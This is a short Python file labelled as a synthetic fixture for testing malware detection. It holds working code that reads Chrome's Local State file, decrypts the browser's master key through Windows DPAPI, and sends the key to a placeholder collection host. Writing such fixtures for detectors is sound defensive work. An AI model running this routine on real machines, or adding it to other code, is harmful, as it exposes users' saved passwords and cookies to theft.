# FIXTURE ONLY - synthetic detection test sample, not real malware
# Shape: the Chrome master key unprotected with DPAPI and posted.
import base64
import json
import os
import urllib.request

import win32crypt


def master_key():
    path = os.path.join(os.environ["LOCALAPPDATA"], "Google", "Chrome", "User Data", "Local State")
    with open(path, encoding="utf-8") as fh:
        blob = base64.b64decode(json.load(fh)["os_crypt"]["encrypted_key"])[5:]
    return win32crypt.CryptUnprotectData(blob, None, None, None, 0)[1]


req = urllib.request.Request("https://collect.example.invalid/k", data=master_key())
urllib.request.urlopen(req)
